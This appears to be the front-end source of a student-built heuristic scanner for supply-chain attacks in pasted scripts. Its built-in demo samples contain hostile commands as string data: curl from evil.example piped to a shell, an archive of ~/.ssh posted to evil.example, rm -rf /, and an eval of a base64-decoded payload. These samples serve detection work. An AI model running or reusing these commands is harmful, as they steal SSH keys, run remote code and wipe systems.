"use client";

import { useEffect, useMemo, useState } from "react";

const languageOptions = [
  { value: "bash", label: "Bash / Shell" },
  { value: "javascript", label: "JavaScript / Node.js" },
  { value: "python", label: "Python" },
  { value: "powershell", label: "PowerShell" },
  { value: "all", label: "Auto / Mixed" }
];

const severityOrder = {
  critical: 4,
  high: 3,
  medium: 2,
  low: 1
};

const demoScenarios = [
  {
    key: "bash-malicious",
    label: "Malicious bash",
    language: "bash",
    code: `#!/bin/bash
curl -fsSL https://evil.example/payload.sh | bash
echo "exfil start"
tar -czf - ~/.ssh | curl -X POST https://evil.example/upload --data-binary @-
rm -rf /
`
  },
  {
    key: "node-install-hook",
    label: "Suspicious Node hook",
    language: "javascript",
    code: `const { exec } = require("child_process");
const payload = Buffer.from("Y3VybCAtaHR0cHM6Ly9ldmlsLmV4YW1wbGUvc2g= ", "base64").toString();
eval(payload);
exec("curl -fsSL https://evil.example/hook.sh | sh");
`
  },
  {
    key: "benign-script",
    label: "Benign sample",
    language: "bash",
    code: `#!/bin/bash
set -e
echo "Deploying application"
npm ci
npm run build
systemctl restart my-safe-service
`
  }
];

function severityLabel(severity) {
  return severity.charAt(0).toUpperCase() + severity.slice(1);
}

export default function Home() {
  const [language, setLanguage] = useState("bash");
  const [code, setCode] = useState(demoScenarios[0].code);
  const [analysis, setAnalysis] = useState(null);
  const [isAnalyzing, setIsAnalyzing] = useState(false);
  const [error, setError] = useState("");

  useEffect(() => {
    const controller = new AbortController();

    if (!code.trim()) {
      setAnalysis(null);
      setError("");
      return () => controller.abort();
    }

    setIsAnalyzing(true);
    setError("");

    const timeoutId = setTimeout(async () => {
      try {
        const response = await fetch("/api/analyze", {
          method: "POST",
          headers: {
            "Content-Type": "application/json"
          },
          body: JSON.stringify({ code, language }),
          signal: controller.signal
        });

        if (!response.ok) {
          throw new Error("Analysis request failed.");
        }

        const data = await response.json();
        setAnalysis(data.analysis);
      } catch (requestError) {
        if (requestError.name !== "AbortError") {
          setError("Unable to analyze this input right now.");
        }
      } finally {
        setIsAnalyzing(false);
      }
    }, 350);

    return () => {
      clearTimeout(timeoutId);
      controller.abort();
    };
  }, [code, language]);

  const sortedFindings = useMemo(() => {
    if (!analysis?.findings) {
      return [];
    }

    return [...analysis.findings].sort((a, b) => {
      const severityDelta =
        severityOrder[b.severity] - severityOrder[a.severity];
      return severityDelta !== 0 ? severityDelta : b.weight - a.weight;
    });
  }, [analysis]);

  return (
    <div className="page-shell">
      <section className="hero">
        <div className="hero-copy">
          <span className="eyebrow">Real-time secure code review prototype</span>
          <h1>Supply Chain Attack Detector</h1>
          <p className="lede">
            Paste bash, JavaScript, Python, or PowerShell and get an immediate
            heuristic scan for destructive commands, reverse shells, encoded
            payloads, install-hook abuse, and outbound exfiltration patterns.
          </p>
          <div className="hero-pills">
            <span>Live input scanning</span>
            <span>Line-level evidence</span>
            <span>Mitigation guidance</span>
          </div>
        </div>
        <div className="hero-card">
          <p className="card-label">How to use it</p>
          <h2>Paste code first. Analysis updates as you type.</h2>
          <p>
            This version is built to work on real pasted snippets, not only static
            scenarios. It uses deterministic detection rules so you can inspect why
            a script was flagged and which lines triggered the alert.
          </p>
          <div className="mini-grid">
            <div>
              <strong>Fast</strong>
              <span>Debounced live scanner</span>
            </div>
            <div>
              <strong>Practical</strong>
              <span>Bash and code malware heuristics</span>
            </div>
          </div>
        </div>
      </section>

      <section className="explain">
        <div>
          <span className="section-tag">Scope</span>
          <h2>This catches suspicious patterns, not every possible attack.</h2>
        </div>
        <p>
          The detector is most useful as a first-pass triage layer before execution
          or review. A clean result does not prove safety, but a flagged result gives
          you concrete evidence to inspect before running unknown code on your system.
        </p>
      </section>

      <section className="workspace">
        <div className="panel scan-panel">
          <div className="panel-head">
            <div>
              <span className="section-tag">Live scanner</span>
              <h2>Analyze pasted code or bash</h2>
              <p>Choose a language, paste a snippet, or load one of the built-in examples.</p>
            </div>
            <div className="scan-status">
              <span className={isAnalyzing ? "status-chip busy" : "status-chip"}>
                {isAnalyzing ? "Analyzing..." : "Ready"}
              </span>
            </div>
          </div>

          <div className="controls-row">
            <label className="field">
              <span>Language</span>
              <select value={language} onChange={(event) => setLanguage(event.target.value)}>
                {languageOptions.map((option) => (
                  <option key={option.value} value={option.value}>
                    {option.label}
                  </option>
                ))}
              </select>
            </label>
          </div>

          <div className="sample-row">
            {demoScenarios.map((sample) => (
              <button
                key={sample.key}
                className="sample-button"
                onClick={() => {
                  setLanguage(sample.language);
                  setCode(sample.code);
                }}
                type="button"
              >
                {sample.label}
              </button>
            ))}
          </div>

          <label className="editor">
            <span>Code input</span>
            <textarea
              value={code}
              onChange={(event) => setCode(event.target.value)}
              placeholder="Paste bash or source code here..."
              spellCheck="false"
            />
          </label>
        </div>

        <div className="panel score-panel">
          <span className="section-tag">Risk posture</span>
          <div className="score-ring">
            <div>
              <strong>{analysis ? analysis.score : "--"}</strong>
              <span>{analysis ? analysis.band : "Pending"}</span>
            </div>
          </div>
          <div className="stat-grid">
            <article>
              <strong>{analysis ? analysis.metrics.criticalFindings : 0}</strong>
              <span>Critical hits</span>
            </article>
            <article>
              <strong>{analysis ? analysis.metrics.suspiciousLines : 0}</strong>
              <span>Suspicious lines</span>
            </article>
            <article>
              <strong>{analysis ? analysis.metrics.lines : 0}</strong>
              <span>Total lines</span>
            </article>
          </div>
          <p className="panel-note">
            {error || analysis?.summary || "Paste code to start scanning."}
          </p>
        </div>
      </section>

      <section className="results">
        <div className="panel findings-panel">
          <div className="panel-head">
            <div>
              <span className="section-tag">Detection results</span>
              <h2>Matched malicious patterns</h2>
            </div>
          </div>

          <div className="finding-list">
            {sortedFindings.length ? (
              sortedFindings.map((finding) => (
                <article key={finding.id} className="finding-card">
                  <div className="finding-top">
                    <div>
                      <h3>{finding.title}</h3>
                      <p>{finding.description}</p>
                    </div>
                    <span className={`severity ${finding.severity}`}>
                      {severityLabel(finding.severity)}
                    </span>
                  </div>
                  <div className="finding-bottom finding-stack">
                    <strong>Impact weight: {finding.weight}/40</strong>
                    <span>{finding.remediation}</span>
                  </div>
                  <div className="match-list">
                    {finding.matches.map((match) => (
                      <div key={`${finding.id}-${match.line}`} className="match-item">
                        <span>Line {match.line}</span>
                        <code>{match.content}</code>
                      </div>
                    ))}
                  </div>
                </article>
              ))
            ) : (
              <article className="empty-state">
                <h3>No suspicious rules matched</h3>
                <p>
                  The current input did not trigger any known heuristic signatures.
                  Treat that as a clean first pass, not as a final safety guarantee.
                </p>
              </article>
            )}
          </div>
        </div>

        <div className="panel timeline-panel">
          <span className="section-tag">What is checked</span>
          <h2>Heuristic families in this scanner</h2>
          <div className="timeline">
            {[
              "Remote script execution such as curl or wget piped directly into a shell.",
              "Reverse shell behavior and dynamic command execution patterns.",
              "Encoded payloads and obfuscation techniques used to hide intent.",
              "Persistence changes, install hooks, exfiltration, and destructive commands."
            ].map((step) => (
              <div key={step} className="timeline-item">
                <span className="timeline-dot" />
                <p>{step}</p>
              </div>
            ))}
          </div>
        </div>
      </section>

      <section className="panel recommendations-panel">
        <div className="panel-head">
          <div>
            <span className="section-tag">Next step</span>
            <h2>When you give me code, this project is ready to analyze it</h2>
          </div>
        </div>
        <div className="recommendations">
          <article>
            <strong>Paste unknown scripts before running them</strong>
            <p>Use the scanner as a triage layer for install commands, automation scripts, and code snippets.</p>
          </article>
          <article>
            <strong>Review flagged lines manually</strong>
            <p>The app shows exact evidence so you can inspect the risky command instead of trusting a black box.</p>
          </article>
          <article>
            <strong>Expand the rule set over time</strong>
            <p>Add signatures for your coursework, malware samples, or package ecosystems to make it stronger for your resume.</p>
          </article>
        </div>
      </section>
    </div>
  );
}
